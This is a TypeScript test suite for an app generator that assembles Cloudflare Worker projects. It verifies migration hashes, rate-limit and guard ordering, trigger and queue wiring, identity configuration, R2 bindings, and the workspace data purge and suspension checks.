    // (edge-traffic-armor is left out: since story 0.21 it ships the px_rate_limits table as its own migration.)
    // Story 2.6: audit-trail adds migration 0002 (capability marker and dedupe key). The migrations after it are
    // renumbered, and the entry's MIGRATIONS list and project.json name them; every other file is as before.
    // Story 2.8: multi-workspace adds migration 0002 (invite email and expiry), with the same effect.
    const noRules = files({ project: "no-rules", bricks: ["multi-workspace", "audit-trail", "cron-alarms"] });
    expect(noRules.files["src/index.ts"]).not.toContain("rateLimit");
    expect(Object.keys(noRules.files).some((f) => f.includes("px_rate_limits"))).toBe(false);
    expect(await hashFiles(noRules.files)).toEqual({
      "migrations/0001_multi-workspace__0001_multi_workspace.sql": "44330d96d93fc7c48c859437e2f78c3ec8daea0381cfab30c94fa80cb0bcaaef",
      "migrations/0002_multi-workspace__0002_invite_email_expiry.sql": "be985aaf4823c0f7740b127cd87b318f37e56cb20cbd904bd98f37858748ff55",
      "migrations/0003_multi-workspace__0003_two_factor_rule.sql": "61e378b2182579b0662c4b661665d3fb5aa1b42e6f0da6dbb401d90305a264a3", // story 14.8: the two-factor rule
      "migrations/0004_audit-trail__0001_audit_trail.sql": "d1d8192cea9a17cc12dde86feb5288e361625590e2c0db652a74edfba10a73a2",
      "migrations/0005_audit-trail__0002_capability_rows.sql": "b1eb19ad77def858554ce31dc5850dc4f0a9a36fb2aa8897e1ad2b12bf7af782",
      "migrations/0006_cron-alarms__0001_cron_alarms.sql": "95631dcb80615aee290bfe058373b28e21881d6409b339709670e034ae062926",
      "migrations/0007_cron-alarms__0002_catch_up.sql": "4d7aa86c89511f06dbf65e841ce31bb7f84d825da41d3317bb84a21921f52011",
      "migrations/0008_shell__px_schedules.sql": "5876bb9226cf588bb29d757b10c46b24ed970f60e1d0964964b734285e11e752",
      // Story 15.11: openapi.json describes answers, errors, placeholders and the workspace header; every other file is as before.
      "openapi.json": "fab7d2ae0ef033d11f1d58544d54f6ea16168c84a7868dee7c4a09a4d40a88bc",
      // Story 6.15: the @poc/* to @tangebricks/* package rename changed package.json, the entry, the privacy manifest and
      // wrangler.jsonc (their imports, dependencies and "Assembled by" headers).
      "package.json": "3d8224a4a5d2183f6c1e631b59b6a38d854dc2a04e8a142c2bca0041c12139ed",
      // Story 3.4: multi-workspace 2.0.0 and audit-trail 1.1.0 (version bumps only) change project.json and BUILD_SHA.
      // Story 3.8: audit-trail 1.2.0 (a version bump only: mcp.* joins the reserved actions; no public-api-keys here, so no
      // /mcp) changes project.json and the entry's BUILD_SHA again. Every other file is as before.
      // Story 3.9: audit-trail 1.3.0 (actor=self and the audit_events.read permission) changes the same two again.
      // v0.6.0: its bricks' patch bumps (NOTICE names the current copyright holders) change the same two again.
      // Story 4.29: audit-trail 1.3.2 (D1 read retries, a version bump) changes the same two again.
      // Story 14.8: multi-workspace 2.2.0 (its migration 0003, which moves the later ones up by one) changes this and the entry.
      // Story 14.46: multi-workspace 3.0.0 (a version bump only, no migration) changes both again.
      // Story 14.54: cron-alarms 2.0.0, and the scheduled handler is the SDK's runAppSchedules.
      // Story 15.8: minor versions for the sub-path exports (version bumps only) change both again.
      "project.json": "2425db7db46ad7a4e88ddccab36f0af2ee4d90fd3a303861fb811f35ae433e56",
      "src/identity.stub.ts": "f6f7e26885eca9904d03068a7f72620808ab584ee1a66c8b41af7e04fd3907f3",
      // Story 6.5: the scheduled handler's env types DB as D1Like (it was unknown), with its type-only import.
      // Story 4.28: the entry registers requestIds() and handleRequestError first; wrangler.jsonc turns Workers Logs on.
      "src/index.ts": "4dbbb3a4ad4bf96736ac491babbd901b1d640758f47ccf0b51e326c8a4d68e1d",
      "src/privacy.generated.ts": "d6a5c5ca60cf0d99689e9b432206ac2e776aaee32d2028593a515f151000a866",
      // Story 14.15: wrangler.jsonc has the flag that lets the app call its own address.
      "wrangler.jsonc": "8c40156fd8f04d9820e64cd1cddf0a943ca1dbdc1a45424107a20daac047f98e",
    });
  });

  test("story 0.21: a brick's rateLimits are mounted with the SDK limiter after its guards and before its routes, and add the px_rate_limits migration", () => {
    const c = catalogOf(
      brick("guard-brick", {
        provides: ["workspace-context"],
        worker: { package: "@x/guard-brick", guard: { export: "wsGuard", capability: "workspace-context" }, routes: [] },
      }),
      brick("limited-brick", {
        requires: ["workspace-context"],
        routePrefixes: ["things"],
        rateLimits: [
          { method: "POST", path: "/things/:thingId/poke", bucket: "things-poke", limit: 7, windowSeconds: 60, key: "param:thingId" },
          { method: "POST", path: "/things/login", bucket: "auth-things", limit: 3, windowSeconds: 600, key: "field:email", failClosed: true },
        ],
        worker: {
          package: "@x/limited-brick",
          routes: [{ factory: "createThings", mountAt: "/api", options: {}, guardWith: "workspace-context", guardPaths: ["/api/things/*"] }],
        },
      }),
    );
    const out = files({ project: "limited-app", bricks: ["guard-brick", "limited-brick"] }, c);
    const entry = out.files["src/index.ts"]!;
    expect(entry).toContain('import { createHttpGuard, handleRequestError, requestIds, rateLimit } from "@tangebricks/sdk";');
    const poke = entry.indexOf(
      'app.on("POST", "/api/things/:thingId/poke", rateLimit({"bucket":"things-poke","limit":7,"windowSeconds":60,"key":"param:thingId"}));',
    );
    const login = entry.indexOf(
      'app.on("POST", "/api/things/login", rateLimit({"bucket":"auth-things","limit":3,"windowSeconds":600,"key":"field:email","failClosed":true}));',
    );
    expect(poke).toBeGreaterThan(-1);
    expect(login).toBeGreaterThan(poke);
    expect(entry.indexOf('app.use("/api/things/*", wsGuard);')).toBeGreaterThan(-1);
    expect(entry.indexOf('app.use("/api/things/*", wsGuard);')).toBeLessThan(poke);
    expect(login).toBeLessThan(entry.indexOf('app.route("/api", createThings('));
    expect(Object.keys(out.files).filter((k) => k.startsWith("migrations/"))).toEqual(["migrations/0001_shell__px_rate_limits.sql"]);
    expect(out.files["migrations/0001_shell__px_rate_limits.sql"]).toContain("CREATE TABLE IF NOT EXISTS px_rate_limits");
    expect(JSON.stringify(files({ project: "limited-app", bricks: ["limited-brick", "guard-brick"] }, c).files)).toBe(JSON.stringify(out.files));
  });

  test("story 14.15: a rate limit the brick counts itself is not mounted, and the app still has the px_rate_limits table", () => {
    const app = (rule: Record<string, unknown>) => {
      const rateLimits = [{ method: "POST", path: "/hooks/:id", bucket: "hooks", limit: 7, windowSeconds: 60, key: "param:id", ...rule }];
      const worker = { package: "@x/hooks-brick", routes: [{ factory: "createHooks", mountAt: "/api", options: {} }] };
      return files(
        { project: "hooks-app", bricks: ["hooks-brick"] },
        catalogOf(brick("hooks-brick", { routePrefixes: ["hooks"], rateLimits, worker } as never)),
      ).files;
    };
    expect(app({})["src/index.ts"]).toContain("rateLimit(");
    const own = app({ countedBy: "brick" });
    expect(own["src/index.ts"]).not.toContain("rateLimit");
    expect(Object.keys(own).filter((k) => k.startsWith("migrations/"))).toEqual(["migrations/0001_shell__px_rate_limits.sql"]);
  });

  test("story 0.21: with several routes, every guard of the brick comes before its limiter, and rule paths use the brick's mount", () => {
    const c = catalogOf(
      brick("guard-brick", {
        provides: ["workspace-context"],
        worker: { package: "@x/guard-brick", guard: { export: "wsGuard", capability: "workspace-context" }, routes: [] },
      }),
      brick("two-route-brick", {
        requires: ["workspace-context"],
        routePrefixes: ["alpha", "beta"],
        rateLimits: [{ method: "POST", path: "/beta/buy", bucket: "beta-buy", limit: 5, windowSeconds: 60, key: "workspace" }],
        worker: {
          package: "@x/two-route-brick",
          routes: [
            { factory: "createAlpha", mountAt: "/v2", options: {}, guardWith: "workspace-context", guardPaths: ["/v2/alpha/*"] },
            { factory: "createBeta", mountAt: "/v2", options: {}, guardWith: "workspace-context", guardPaths: ["/v2/beta/*"] },
          ],
        },
      }),
    );
    const entry = files({ project: "two-route-app", bricks: ["guard-brick", "two-route-brick"] }, c).files["src/index.ts"]!;
    const limiter = entry.indexOf('app.on("POST", "/v2/beta/buy", rateLimit(');
    expect(limiter).toBeGreaterThan(-1);
    expect(entry.indexOf('app.use("/v2/alpha/*", wsGuard);')).toBeLessThan(limiter);
    expect(entry.indexOf('app.use("/v2/beta/*", wsGuard);')).toBeLessThan(limiter);
    expect(limiter).toBeLessThan(entry.indexOf('app.route("/v2", createAlpha('));
    expect(limiter).toBeLessThan(entry.indexOf('app.route("/v2", createBeta('));
  });

  test("story 0.21: the manifest schema refuses a rateLimits entry with a non-positive number, an unknown key or a bad path", async () => {
    const { ManifestSchema } = await import("../src/schemas.ts");
    const manifest = (rule: Record<string, unknown>) => ({
      manifestVersion: 2,
      kind: "brick",
      id: "rl-brick",
      version: "1.0.0",
      trust: "first-party",
      routePrefixes: ["things"],
      rateLimits: [{ method: "POST", path: "/things/:id", bucket: "things-x", limit: 1, windowSeconds: 60, key: "ip", ...rule }],
      worker: { package: "@x/rl-brick", routes: [] },
    });
    expect(ManifestSchema.safeParse(manifest({})).success).toBe(true);
    expect(ManifestSchema.safeParse(manifest({ key: "param:id", failClosed: true })).success).toBe(true);
    expect(ManifestSchema.safeParse(manifest({ countedBy: "brick" })).success).toBe(true);
    for (const rule of [
      { limit: 0 },
      { windowSeconds: -1 },
      { limit: 1.5 },
      { key: "cookie:session" },
      { path: "things" },
      { path: "/things/../x" },
      { method: "TRACE" },
      { countedBy: "nobody" },
    ]) {
      expect(ManifestSchema.safeParse(manifest(rule)).success, JSON.stringify(rule)).toBe(false);
    }
  });

  test("emits one Cron Trigger (* * * * *), px_schedules migration,scheduled() dispatcher, queue bindings, and queue(batch) dispatcher when bricks declare triggers", () => {
    const c = catalogOf(
      brick(
        "sched-brick",
        {
          migrations: ["migrations/0001_sched.sql"],
          triggers: {
            schedules: [
              { id: "sweep-a", cron: "*/5 * * * *", handler: "handleSweepA" },
              { id: "sweep-b", cron: "0 * * * *", handler: "handleSweepB" },
            ],
          },
        },
        { "migrations/0001_sched.sql": "-- sched" },
      ),
      brick("queue-brick", {
        triggers: {
          queues: [
            { id: "alpha-jobs", handler: "consumeAlpha", maxBatch: 15, dlq: true },
            { id: "beta-jobs", handler: "consumeBeta", maxBatch: 5, dlq: false },
          ],
        },
      }),
    );

    const out = files({ project: "triggered-app", bricks: ["sched-brick", "queue-brick"] }, c);
    expect(Object.keys(out.files).filter((k) => k.startsWith("migrations/"))).toEqual([
      "migrations/0001_sched-brick__0001_sched.sql",
      "migrations/0002_shell__px_schedules.sql",
    ]);
    expect(out.files["migrations/0002_shell__px_schedules.sql"]).toContain("CREATE TABLE IF NOT EXISTS px_schedules");

    const wrangler = JSON.parse(out.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler.triggers).toEqual({ crons: ["* * * * *"] });
    expect(wrangler.queues).toEqual({
      producers: [
        { binding: "ALPHA_JOBS", queue: "alpha-jobs" },
        { binding: "BETA_JOBS", queue: "beta-jobs" },
      ],
      consumers: [
        { queue: "alpha-jobs", max_batch_size: 15, dead_letter_queue: "alpha-jobs-dlq" },
        { queue: "beta-jobs", max_batch_size: 5 },
      ],
    });

    const entry = out.files["src/index.ts"]!;
    expect(entry).toContain('import { handleSweepA, handleSweepB } from "@x/sched-brick";');
    expect(entry).toContain('import { consumeAlpha, consumeBeta } from "@x/queue-brick";');
    // Story 14.54: the dispatcher itself is the SDK's runAppSchedules (its claims are tested there).
    expect(entry).toContain("await runAppSchedules({");
    expect(entry).toContain('{ brickId: "sched-brick", id: "sweep-a", run: (input) => handleSweepA(input) },');
    expect(entry).toContain('case "alpha-jobs":');
    expect(entry).toContain('case "beta-jobs":');
    expect(entry).toContain("fetch: app.fetch,");
    expect(entry).toContain("scheduled,");
    expect(entry).toContain("queue,");
  });

  test("refuses two bricks that declare the same queue id", () => {
    const c = catalogOf(
      brick("left", { triggers: { queues: [{ id: "shared-q", handler: "runLeft", maxBatch: 10, dlq: true }] } }),
      brick("right", { triggers: { queues: [{ id: "shared-q", handler: "runRight", maxBatch: 10, dlq: true }] } }),
    );
    expect(errors({ project: "p", bricks: ["left", "right"] }, c)).toEqual(['queue "shared-q" is declared by both left and right; enable only one']);
  });

  test("pluggable identity mounts core-auth sessionMiddleware or any custom user-identity brick guard, and refuses invalid identity configs", () => {
    const coreAuthOut = files({
      project: "authed-app",
      identity: "core-auth",
      bricks: ["multi-workspace", { id: "core-auth", config: { authProfile: "paid" } }],
    });
    expect(coreAuthOut.files["src/identity.stub.ts"]).toBeUndefined();
    expect(coreAuthOut.files["src/index.ts"]).not.toContain("stubIdentity");
    expect(coreAuthOut.files["src/index.ts"]).toContain('import { createAuthRoutes, sessionMiddleware } from "@tangebricks/core-auth";');
    expect(coreAuthOut.files["src/index.ts"]).toContain('app.use("/api/*", sessionMiddleware);');
    expect(JSON.parse(coreAuthOut.files["project.json"]!).identity).toBe("core-auth");

    // Refuses identity: "core-auth" when core-auth is not enabled in bricks
    expect(
      errors({
        project: "authed-app",
        identity: "core-auth",
        bricks: ["multi-workspace"],
      }),
    ).toEqual(['identity "core-auth" requires brick "core-auth" to be enabled in bricks']);

    // Refuses an enabled brick that does not provide user-identity
    expect(
      errors({
        project: "authed-app",
        identity: "multi-workspace",
        bricks: ["multi-workspace"],
      }),
    ).toEqual(['identity "multi-workspace" does not provide "user-identity"']);

    // Supports any custom brick that provides user-identity and declares a worker.guard (D8)
    const customCatalog = catalogOf(
      brick("custom-auth", {
        provides: ["user-identity"],
        worker: {
          package: "@x/custom-auth",
          guard: { export: "customAuthGuard", capability: "user-identity" },
          routes: [{ factory: "createCustomAuthRoutes", mountAt: "/api", options: {}, guardPaths: [] }],
        },
      }),
    );
    const customOut = files({ project: "custom-app", identity: "custom-auth", bricks: ["custom-auth"] }, customCatalog);
    expect(customOut.files["src/index.ts"]).toContain('import { createCustomAuthRoutes, customAuthGuard } from "@x/custom-auth";');
    expect(customOut.files["src/index.ts"]).toContain('app.use("/api/*", customAuthGuard);');
  });
});

describe("conditional INTEGRATION_BLOBS R2 binding emission (AC4)", () => {
  const binaryCatalog: Catalog = {
    ...catalog,
    integrations: {
      ...catalog.integrations,
      storage: {
        manifest: {
          app: "storage",
          name: "Storage Service",
          version: "1.0.0",
          operations: [
            {
              operationId: "downloadPdf",
              description: "Download PDF",
              method: "GET",
              path: "/files/pdf",
              response: { binary: true, contentType: "application/pdf" },
            },
            {
              operationId: "uploadMultipart",
              description: "Upload file",
              method: "POST",
              path: "/files/upload",
              body: { contentType: "multipart/form-data" },
            },
            {
              operationId: "uploadStream",
              description: "Stream octet",
              method: "POST",
              path: "/files/stream",
              body: { contentType: "application/octet-stream" },
            },
            {
              operationId: "getJsonData",
              description: "Get JSON data",
              method: "GET",
              path: "/files/meta",
              response: { binary: false, contentType: "application/json" },
            },
          ],
        } as any,
        nodes: [],
      },
    },
  };

  test("emits INTEGRATION_BLOBS R2 bucket binding in wrangler.jsonc when graph has binary response operation", () => {
    const bp = {
      project: "proj-binary-res",
      bricks: ["multi-workspace"],
      workflows: [
        {
          id: "wf-download",
          name: "Download Workflow",
          nodes: [
            {
              id: "step1",
              type: "int:storage.downloadPdf",
              data: { operationId: "downloadPdf" },
            },
          ],
        },
      ],
    };
    const res = files(bp, binaryCatalog);
    const wrangler = JSON.parse(res.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler.r2_buckets).toEqual([{ binding: "INTEGRATION_BLOBS", bucket_name: "proj-binary-res-blobs" }]);
  });

  test("emits INTEGRATION_BLOBS R2 bucket binding in wrangler.jsonc when graph has binary request content-type", () => {
    const bp = {
      project: "proj-binary-req",
      bricks: ["multi-workspace"],
      workflows: [
        {
          id: "wf-upload",
          name: "Upload Workflow",
          nodes: [
            {
              id: "step1",
              type: "int:storage.uploadMultipart",
              data: { operationId: "uploadMultipart" },
            },
          ],
        },
      ],
    };
    const res = files(bp, binaryCatalog);
    const wrangler = JSON.parse(res.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler.r2_buckets).toEqual([{ binding: "INTEGRATION_BLOBS", bucket_name: "proj-binary-req-blobs" }]);
  });

  test("omits r2_buckets and INTEGRATION_BLOBS from wrangler.jsonc when graph has only non-binary operations", () => {
    const bp = {
      project: "proj-non-binary",
      bricks: ["multi-workspace"],
      workflows: [
        {
          id: "wf-meta",
          name: "Meta Workflow",
          nodes: [
            {
              id: "step1",
              type: "int:storage.getJsonData",
              data: { operationId: "getJsonData" },
            },
          ],
        },
      ],
    };
    const res = files(bp, binaryCatalog);
    const wrangler = JSON.parse(res.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler.r2_buckets).toBeUndefined();
    expect(res.files["wrangler.jsonc"]).not.toContain("INTEGRATION_BLOBS");
  });

  test("omits r2_buckets and INTEGRATION_BLOBS from wrangler.jsonc when blueprint has no workflows", () => {
    const bp = {
      project: "proj-no-wf",
      bricks: ["multi-workspace"],
    };
    const res = files(bp, binaryCatalog);
    const wrangler = JSON.parse(res.files["wrangler.jsonc"]!.replace(/^\/\/.*\n/, ""));
    expect(wrangler.r2_buckets).toBeUndefined();
    expect(res.files["wrangler.jsonc"]).not.toContain("INTEGRATION_BLOBS");
  });
});

describe("story 1.10: workspace delete cascade and suspension enforcement", () => {
  const ws = (guard: Record<string, unknown> = { suspension: "refuseSuspended" }, extra: Partial<Catalog["bricks"][string]["manifest"]> = {}) =>
    brick("ws-brick", {
      provides: ["workspace-context"],
      worker: {
        package: "@x/ws-brick",
        guard: { export: "wsGuard", capability: "workspace-context", ...guard },
        routes: [{ factory: "createWs", mountAt: "/api", options: { purge: { $workspaceData: "purgeWorkspaceData" } }, guardPaths: [] }],
      },
      ...extra,
    });
  const notesSql = [
    "CREATE TABLE IF NOT EXISTS notes (id TEXT PRIMARY KEY, workspace_id TEXT NOT NULL);",
    "CREATE TABLE IF NOT EXISTS note_tags (id TEXT PRIMARY KEY, workspace_id TEXT NOT NULL, note_id TEXT REFERENCES notes(id));",
    "CREATE TABLE IF NOT EXISTS note_audit (id TEXT PRIMARY KEY, workspace_id TEXT NOT NULL);",
    "CREATE TABLE IF NOT EXISTS note_trash (id TEXT PRIMARY KEY, workspace_id TEXT NOT NULL, deleted_at TEXT);",
    "CREATE TABLE IF NOT EXISTS note_kinds (id TEXT PRIMARY KEY);",
  ].join("\n");
  const notes = (
    workspaceData: NonNullable<Catalog["bricks"][string]["manifest"]["workspaceData"]>,
    extra: Partial<Catalog["bricks"][string]["manifest"]> = {},
  ) =>
    brick(
      "notes-brick",
      {
        requires: ["workspace-context"],
        routePrefixes: ["notes"],
        migrations: ["migrations/0001.sql"],
        globalTables: [{ table: "note_kinds", reason: "Shared list of kinds." }],
        privacy: { tables: {}, hookTables: ["notes", "note_tags", "note_audit", "note_trash"] },
        workspaceData,
        worker: {
          package: "@x/notes-brick",
          routes: [{ factory: "createNotes", mountAt: "/api", options: {}, guardWith: "workspace-context", guardPaths: ["/api/notes", "/api/notes/*"] }],
        },
        ...extra,
      },
      { "migrations/0001.sql": notesSql },
    );
  const both = ["ws-brick", "notes-brick"];

  test("the purge lists every declared table in reverse install order, tombstones by deleted_at, and never a global table", () => {
    const c = catalogOf(
      ws(),
      notes({ tables: [{ table: "notes" }, { table: "note_audit", tombstone: true }, { table: "note_trash", tombstone: true }, { table: "note_tags" }] }),
    );
    const entry = files({ project: "p", bricks: both }, c).files["src/index.ts"]!;
    const sql = /const WORKSPACE_PURGE_BRICK_SQL: ReadonlyArray<string> = (\[[\s\S]*?\]);/.exec(entry)?.[1];
    expect(JSON.parse(sql!)).toEqual([
      "UPDATE \"note_trash\" SET deleted_at = datetime('now') WHERE workspace_id = ? AND deleted_at IS NULL",
      'DELETE FROM "note_tags" WHERE workspace_id = ?',
      'DELETE FROM "notes" WHERE workspace_id = ?',
    ]);
    expect(entry).toContain("// Kept for audit (tombstone tables without a deleted_at column): note_audit.");
    expect(entry).not.toContain('"note_kinds"');
    expect(entry).toContain("createWs({ purge: purgeWorkspaceData })");
    expect(entry).toContain("WORKSPACE_PURGE_SQL.slice(i, i + 25)");
  });

  test("px_schedules is purged when the shell table is emitted, and object prefixes are listed with their binding", () => {
    const c = catalogOf(
      ws(),
      notes(
        { tables: [{ table: "notes" }], objectPrefixes: [{ binding: "FILES", prefix: "ws/{workspaceId}/notes/" }] },
        { bindings: { FILES: "r2" }, triggers: { schedules: [{ id: "tick", cron: "* * * * *", handler: "onTick" }] } },
      ),
    );
    const entry = files({ project: "p", bricks: both }, c).files["src/index.ts"]!;
    const sql = JSON.parse(/const WORKSPACE_PURGE_SHELL_SQL: ReadonlyArray<string> = (\[[\s\S]*?\]);/.exec(entry)![1]!);
    expect(sql[0]).toBe('DELETE FROM "px_schedules" WHERE workspace_id = ?');
    expect(entry).toContain(
      'const WORKSPACE_PURGE_OBJECTS: ReadonlyArray<{ binding: string; prefix: string }> = [{"binding":"FILES","prefix":"ws/{workspaceId}/notes/"}];',
    );
    // Without schedules there is no px_schedules statement.
    const plain = files({ project: "p", bricks: both }, catalogOf(ws(), notes({ tables: [{ table: "notes" }] }))).files["src/index.ts"]!;
    expect(plain).not.toContain("px_schedules");
  });

  test("a bad declaration is refused: a table not created, without workspace_id, an undeclared binding, a prefix that is not one workspace's", async () => {
    expect(errors({ project: "p", bricks: both }, catalogOf(ws(), notes({ tables: [{ table: "ghost" }] })))).toEqual([
      'notes-brick declares workspaceData table "ghost", which its migrations do not create',
    ]);
    expect(errors({ project: "p", bricks: both }, catalogOf(ws(), notes({ tables: [{ table: "note_kinds" }] })))).toEqual([
      'notes-brick declares workspaceData table "note_kinds", which has no workspace_id column',
    ]);
    expect(
      errors({ project: "p", bricks: both }, catalogOf(ws(), notes({ tables: [], objectPrefixes: [{ binding: "FILES", prefix: "ws/{workspaceId}/" }] }))),
    ).toEqual(['notes-brick declares workspaceData objects in binding "FILES", which is not an R2 binding in its bindings']);
    // A binding of another type (a KV namespace here) is refused too: R2 is the only store listed and deleted by prefix.
    const kv = notes({ tables: [], objectPrefixes: [{ binding: "FILES", prefix: "ws/{workspaceId}/" }] }, { bindings: { FILES: "kv" } });
    expect(errors({ project: "p", bricks: both }, catalogOf(ws(), kv))).toEqual([
      'notes-brick declares workspaceData objects in binding "FILES", which is not an R2 binding in its bindings',
    ]);
    const { ManifestSchema } = await import("../src/schemas.ts");
    const withPrefix = (prefix: string) =>
      ManifestSchema.safeParse({ ...notes({ tables: [], objectPrefixes: [{ binding: "FILES", prefix }] }).manifest, bindings: { FILES: "r2" } }).success;
    expect(withPrefix("ws/{workspaceId}/notes/")).toBe(true);
    expect(withPrefix("ws/{workspaceId}")).toBe(false);
    expect(withPrefix("ws/")).toBe(false);
    expect(withPrefix("{workspaceId}/x/")).toBe(false);
    // The schema (and so catalog:conformance) refuses a binding that is not declared as R2.
    const issues = (bindings: unknown) =>
      ManifestSchema.safeParse({
        ...notes({ tables: [], objectPrefixes: [{ binding: "FILES", prefix: "ws/{workspaceId}/" }] }).manifest,
        bindings,
      }).error?.issues.map((i) => i.message) ?? [];
    expect(issues({ FILES: "r2" })).toEqual([]);
    for (const bindings of [{ FILES: "kv" }, ["FILES"], undefined]) {
      expect(issues(bindings)).toContain('workspaceData objectPrefixes binding "FILES" must be declared as an R2 binding ("r2") in bindings');
    }
  });

  test("the generated purge pages through the bucket, deletes only the workspace's keys, and refuses an id with a slash before any delete", async () => {
    const ts = (await import("typescript")).default;
    const c = catalogOf(
      ws(),
      notes({ tables: [{ table: "notes" }], objectPrefixes: [{ binding: "FILES", prefix: "ws/{workspaceId}/notes/" }] }, { bindings: { FILES: "r2" } }),
    );
    const entry = files({ project: "p", bricks: both }, c).files["src/index.ts"]!;
    const start = entry.indexOf("const WORKSPACE_PURGE_SHELL_SQL");
    const end = entry.indexOf("\n}\n", entry.indexOf("async function purgeWorkspaceData")) + 3;
    const js = ts.transpileModule(`function make() {\n${entry.slice(start, end)}\nreturn purgeWorkspaceData;\n}`, {
      compilerOptions: { target: ts.ScriptTarget.ES2022 },
    }).outputText;
    const purge = new Function(`${js}\nreturn make();`)() as (env: Record<string, unknown>, workspaceId: string) => Promise<void>;

    const keys = new Set([...[1, 2, 3, 4, 5].map((n) => `ws/wsA/notes/${n}`), "ws/wsA2/notes/1", "ws/wsB/notes/1", "ws/wsA/other/1"]);
    const lists: Array<{ prefix: string; cursor?: string }> = [];
    const bucket = {
      async list(o: { prefix: string; cursor?: string }) {
        lists.push(o);
        const all = [...keys].filter((k) => k.startsWith(o.prefix)).sort();
        const from = o.cursor ? Number(o.cursor) : 0;
        const page = all.slice(from, from + 2);
        const truncated = from + 2 < all.length;
        return { objects: page.map((key) => ({ key })), truncated, ...(truncated ? { cursor: String(from + 2) } : {}) };
      },
      async delete(ks: string[]) {
        // Deleting does not shift the fake's cursor (a cursor names a position in the original listing).
        for (const k of ks) deleted.push(k);
      },
    };
    const deleted: string[] = [];
    const batches: string[][] = [];
    const db = {
      prepare: (sql: string) => ({ bind: (id: string) => `${sql} [${id}]` }),
      batch: async (statements: string[]) => {
        batches.push(statements);
        return [];
      },
    };

    await purge({ DB: db, FILES: bucket }, "wsA");
    expect(deleted.sort()).toEqual([1, 2, 3, 4, 5].map((n) => `ws/wsA/notes/${n}`));
    expect(lists).toEqual([{ prefix: "ws/wsA/notes/" }, { prefix: "ws/wsA/notes/", cursor: "2" }, { prefix: "ws/wsA/notes/", cursor: "4" }]);
    expect(batches).toEqual([['DELETE FROM "notes" WHERE workspace_id = ? [wsA]']]);

    deleted.length = 0;
    batches.length = 0;
    lists.length = 0;
    for (const bad of ["ws/A", "wsA/", "", "a".repeat(65)]) {
      await expect(purge({ DB: db, FILES: bucket }, bad)).rejects.toThrow("invalid workspace id");
    }
    expect(lists).toEqual([]);
    expect(deleted).toEqual([]);
    expect(batches).toEqual([]);
  });

  test("each guard's own suspension check is mounted right after it on every guarded path", () => {
    const entry = files({ project: "p", bricks: both }, catalogOf(ws(), notes({ tables: [{ table: "notes" }] }))).files["src/index.ts"]!;
    for (const path of ["/api/notes", "/api/notes/*"])
      expect(entry).toContain(`app.use("${path}", wsGuard);\napp.use("${path}", notSuspended_workspace_context);`);
    expect(entry).toContain('import { createWs, refuseSuspended, wsGuard } from "@x/ws-brick";');
    expect(entry).toContain("const notSuspended_workspace_context = (c: any, next: any) => (suspensionExempt(c) ? next() : refuseSuspended(c, next));");
    for (const e of SUSPENSION_EXEMPT) expect(entry).toContain(`  // ${e.method} ${e.path}: ${e.reason}`);

    // A second guard capability gets its own check, wrapping its own suspension export.
    const other = brick("org-brick", {
      provides: ["org-context"],
      worker: { package: "@x/org-brick", guard: { export: "orgGuard", capability: "org-context", suspension: "refuseFrozenOrg" }, routes: [] },
    });
    const orgRoutes = brick("org-things", {
      requires: ["org-context"],
      routePrefixes: ["orgs"],
      worker: {
        package: "@x/org-things",
        routes: [{ factory: "createOrgThings", mountAt: "/api", options: {}, guardWith: "org-context", guardPaths: ["/api/orgs/*"] }],
      },
    });
    const two = files(
      { project: "p", bricks: [...both, "org-brick", "org-things"] },
      catalogOf(ws(), notes({ tables: [{ table: "notes" }] }), other, orgRoutes),
    ).files["src/index.ts"]!;
    expect(two).toContain('app.use("/api/orgs/*", orgGuard);\napp.use("/api/orgs/*", notSuspended_org_context);');
    expect(two).toContain("const notSuspended_org_context = (c: any, next: any) => (suspensionExempt(c) ? next() : refuseFrozenOrg(c, next));");
    expect(two).toContain('app.use("/api/notes/*", wsGuard);\napp.use("/api/notes/*", notSuspended_workspace_context);');

    // A guard without a suspension export mounts no check.
    const plain = catalogOf(ws({}), notes({ tables: [{ table: "notes" }] }));
    expect(files({ project: "p", bricks: both }, plain).files["src/index.ts"]).not.toContain("notSuspended");
  });

  test("the emitted entry names no declared entity and has no .test( call (H8, H6)", () => {
    const entry = files(INVOICE_FLOW_BLUEPRINT).files["src/index.ts"]!;
    // Only guard lines and the readiness manifest's migration names may name an entity (as test/support/scan.ts checks).
    const named = entry.split("\n").filter((line) => line.includes("invoices"));
    expect(named.every((line) => line.startsWith('app.use("/api/invoices') || line.includes('"name": "0010_entity__invoices.sql"'))).toBe(true);
    expect(entry).not.toContain("ent_invoices");
    expect(entry).toContain("tableName(entity)");
    expect(entry).toContain('import entities from "./entities.json";');
    expect(entry).not.toContain(".test(");
  });

  test("the allowlist matches on method and exact path shape only", () => {
    const exempt = (method: string, path: string) => SUSPENSION_EXEMPT.some((e) => e.method === method && new RegExp(exemptPathPattern(e.path)).test(path));
    expect(exempt("POST", "/api/privacy/export")).toBe(true);
    expect(exempt("GET", "/api/privacy/erasure/req-1")).toBe(true);
    expect(exempt("GET", "/api/privacy/export")).toBe(false);
    expect(exempt("POST", "/api/privacy/consents")).toBe(false);
    expect(exempt("DELETE", "/api/privacy/workspace")).toBe(false);
    expect(exempt("GET", "/api/privacy/erasure/req-1/extra")).toBe(false);
    expect(exempt("POST", "/api/privacy/exportx")).toBe(false);
  });
});
